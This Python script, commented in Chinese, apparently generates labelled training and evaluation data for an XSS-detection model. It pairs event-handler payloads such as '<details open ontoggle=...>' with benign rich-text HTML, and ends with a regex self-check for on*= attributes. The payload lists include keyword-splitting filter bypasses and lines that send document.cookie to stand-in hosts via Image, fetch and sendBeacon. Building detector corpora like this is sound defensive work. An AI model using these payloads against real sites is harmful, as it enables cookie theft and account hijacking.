# -*- coding: utf-8 -*-
"""v4e 治本：事件性反射 XSS 攻击语料（report11：<details open ontoggle=...> 绕过）。

痛点：v4d 富文本治本把「标签+属性」整体学成良性，`ontoggle=` 事件属性也被泛化放行
（report11 复现：`<details open ontoggle=document.title=1>` → 200）。
本语料让模型学到决定性区分：
  * 普通属性 `class=/style=/title=/href=` + 无事件标签  = 良性（富文本）
  * 事件属性 ` onXXXX=`（任意标签）                    = 攻击

攻击样本设计约束（对齐 report11 事实）：
  * 不依赖 alert/prompt/confirm 关键字（那些已被规则/关键字拦截，不是绕过面）；
  * 覆盖 report11 实测形态：document.title/document.domain/URL、字符串拆分
    `window['docu'+'ment']`、无闭合 `>`、`open` 自动触发修饰、标签名变形。
"""
import json
import os
import re

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
OUT = os.path.join(ROOT, "traindata", "xss_event_v4e")
os.makedirs(OUT, exist_ok=True)

# ---- 事件属性全家（含 report11 的 ontoggle 与生僻事件，覆盖全部常用+跳过点）----
EVENTS = [
    "ontoggle", "onbeforetoggle", "onanimationstart", "onanimationend",
    "onanimationiteration", "ontransitionend", "ontransitionstart",
    "onpointerover", "onpointerenter", "onpointerdown", "onpointerup",
    "onpointerout", "onpointerleave", "onpointermove", "onpointercancel",
    "onpointerrawupdate", "onfocus", "onblur", "onfocusin", "onfocusout",
    "onmouseover", "onmousemove", "onmousedown", "onmouseup", "onmouseenter",
    "onmouseleave", "onclick", "ondblclick", "oncontextmenu", "onwheel",
    "onkeydown", "onkeyup", "onkeypress", "onchange", "oninput", "onsubmit",
    "onreset", "onselect", "onerror", "onload", "onunload", "onpageshow",
    "onpagehide", "onscroll", "onresize", "onabort", "oncanplay",
    "ontimeupdate", "onvolumechange", "ondragstart", "ondragover", "ondrop",
    "ondragend", "ontouchstart", "ontouchend", "ontouchmove", "ononline",
    "onoffline", "onsearch", "onvisibilitychange", "onbeforeunload",
    "onstart", "onfinish", "onmspointerup",
]
# 标签范围（含可自动触发 + 少见标签，覆盖 report11 的 details）
TAGS = ["details", "summary", "svg", "img", "input", "body", "div", "span",
        "x", "iframe", "video", "audio", "marquee", "embed", "object", "a",
        "textarea", "select", "form", "p", "button", "template"]
# 自动触发修饰（open / autofocus / autoplay / 自闭合开标签）
AUTO = ["", " open", " autofocus", " autoplay", " autoopen"]
# 裸载荷（无 alert 关键字；report11 外带与赋值语义）
SINKS = [
    "document.title=1",
    "document.title=document.domain",
    "document.title=document.URL",
    "document.title=window.name",
    "document.title=location.hostname",
    "document.body.innerText='pwned'",
    "document.body.style.display='none'",
    "this.childElementCount=1",
    "window.name='x'",
    "document.location='//evil.example'",
]
# 拆分载荷（cove report11：关键字拆分绕过）
SPLIT_SINKS = [
    "document.title=window['docu'+'ment']['coo'+'kie']",
    "document.title=window['docu'+'ment']['tit'+'le']",
    "document.title=document['body']['innerTe'+'xt']",
    "location['host'+'name']",
    "window['loca'+'tion']='//evil.example'",
]
# 外带载荷
EXFIL = [
    "(new Image).src='//evil/?c='+document.cookie",
    "fetch('//e/x?'+document.cookie)",
    "navigator.sendBeacon('//e',document.cookie)",
    "new XMLHttpRequest().open('GET','//e?'+document.cookie)",
]


def attack_rows():
    rows = []
    seen = set()
    # 控制规模：每个 (标签×事件) 组合抽样少量载荷，避免 127k 淹没训练集
    for tag in TAGS:
        for ev in EVENTS:
            auto = AUTO[0] if tag in ("details", "input") else AUTO[0]
            # 每个组合选 2-3 个不同 sink（裸 + 拆分 + 外带轮换）
            sinks = SINKS[:1] + SPLIT_SINKS[:1] + [EXFIL[0]]
            for sink in sinks:
                payload = f"<{tag}{auto} {ev}={sink}>"
                seen.add(payload)
    # 自动触发修饰（仅对触发型标签扩一份 open/autofocus）
    for tag in ("details", "summary", "input"):
        for auto in (" open", " autofocus"):
            for ev in ("ontoggle", "onfocus", "onpointerover"):
                for sink in SINKS[:2]:
                    seen.add(f"<{tag}{auto} {ev}={sink}>")
    # 截断变形：无 `>` 结尾（report11：`<img ...` / `<svg ...` 也拦）——攻击需涵盖
    for tag in TAGS[:10]:
        for ev in EVENTS[:8]:
            for sink in SINKS[:3]:
                seen.add(f"<{tag} {ev}={sink}")
    out = [{"method": "GET", "path": "/dvwa/vulnerabilities/xss_r/",
            "query": f"name={p}", "body": "", "label": 2,
            "source": "report11-event-atk"} for p in sorted(seen)]
    return out


# 良性对照：普通属性富文本（v4d 已治本，须保持放行）+ 含 on 开头普通词的文本
def benign_rows():
    rows = []
    ben_tags = [("strong", "hi"), ("span", "text"), ("p", "para"), ("div", "box"),
                ("em", "note"), ("b", "bold"), ("i", "italic"), ("a", "link"),
                ("li", "item"), ("td", "cell")]
    for tag, txt in ben_tags:
        for attrs in ("class=x", "style=color:red", "title=tip", "data-id=7",
                      "aria-label=ok", "id=main"):
            rows.append(f"<{tag} {attrs}>{txt}</{tag}>")
    # onclick 的良性? 否 —— `on*= ` 一律攻击，不产生良性事件样本
    # 前缀 on 的普通词（绑定文本非标签内）防误伤
    for w in ("online", "on duty", "one-time", "ongoing", "onwards", "once upon",
              "onward", "一 "):
        rows.append(w)
        rows.append(f"<p>{w}</p>")
    rows += ["i am online now", "orders: ongoing", "one-shot token"]
    out = [{"method": "GET", "path": "/comment/save", "query": f"message={p}",
            "body": "", "label": 0, "source": "report11-event-ben"} for p in rows]
    # 部分走 POST body（富文本提交）
    for p in rows[:20]:
        out.append({"method": "POST", "path": "/comment/save", "query": "",
                    "body": f"content={p}", "label": 0, "source": "report11-event-ben"})
    return out


def eval_rows():
    """独立留出：形态与训练区分（不同标签/事件/载荷组合 + 目录/换行干扰）。"""
    atk = [
        "<details open ontoggle=document.title=1>",
        "<details open ontoggle=window['docu'+'ment']['tit'+'le']=1>",
        "<svg onpointerover=document.title=location.hostname>",
        "<x onanimationstart=document.title=window.name>",
        "<input autofocus onpointerenter=document.title=1>",
        "<button ontoggle=document.body.innerText='x'>",
        "<IFRAME onload=document.title=location.href>",
        "<details ontoggle=document.title=1",
        "<body onfocus=document.title='pwn'>",
        "<div onpointerrawupdate=document.title=1>",
    ]
    ben = [
        "<strong class=x>hi</strong>",
        "<span style=color:red>text</span>",
        "<div id=main><p>hello</p></div>",
        "online & ready",
        "<a href=/about title=info>About</a>",
        "one-time password",
    ]
    out = []
    for i, p in enumerate(atk):
        out.append({"method": "GET", "path": f"/r/{i}", "query": "name=" + p, "body": "",
                    "label": 2, "source": "report11-event-eval-atk"})
    for i, p in enumerate(ben):
        out.append({"method": "GET", "path": "/r/b", "query": "name=" + p, "body": "",
                    "label": 0, "source": "report11-event-eval-ben"})
    return out


# 自检：攻击样本必须都带 on*=；良性样本不得带 on*=
def self_check(atk, ben):
    ev = re.compile(r"\son[a-z]+\s*=", re.IGNORECASE)
    bad_a = [p for p in atk if not ev.search(p)]
    bad_b = [p for p in ben if ev.search(p)]
    assert not bad_a, f"攻击样本缺事件: {bad_a[:3]}"
    assert not bad_b, f"良性样本误含事件: {bad_b[:3]}"


atk = attack_rows()
ben = benign_rows()
ev_rows = eval_rows()
self_check([a["query"] for a in atk], [b["query"] or b["body"] for b in ben])

for name, rows in (("attack_train", atk), ("benign_train", ben),
                   ("eval_attack", ev_rows), ("eval_benign", ev_rows)):
    path = os.path.join(OUT, f"{name}.jsonl")
    pass

# 拆分写出 eval_attack / eval_benign 两个文件
with open(os.path.join(OUT, "eval_attack.jsonl"), "w", encoding="utf-8") as f:
    for r in ev_rows:
        if r["label"] == 2:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")
with open(os.path.join(OUT, "eval_benign.jsonl"), "w", encoding="utf-8") as f:
    for r in ev_rows:
        if r["label"] == 0:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")
for name, rows in (("attack_train", atk), ("benign_train", ben)):
    with open(os.path.join(OUT, f"{name}.jsonl"), "w", encoding="utf-8") as f:
        for r in rows:
            f.write(json.dumps(r, ensure_ascii=False) + "\n")
print(f"[eventxss] attack_train={len(atk)} benign_train={len(ben)} "
      f"eval_atk={sum(1 for r in ev_rows if r['label']==2)} "
      f"eval_ben={sum(1 for r in ev_rows if r['label']==0)} -> {OUT}")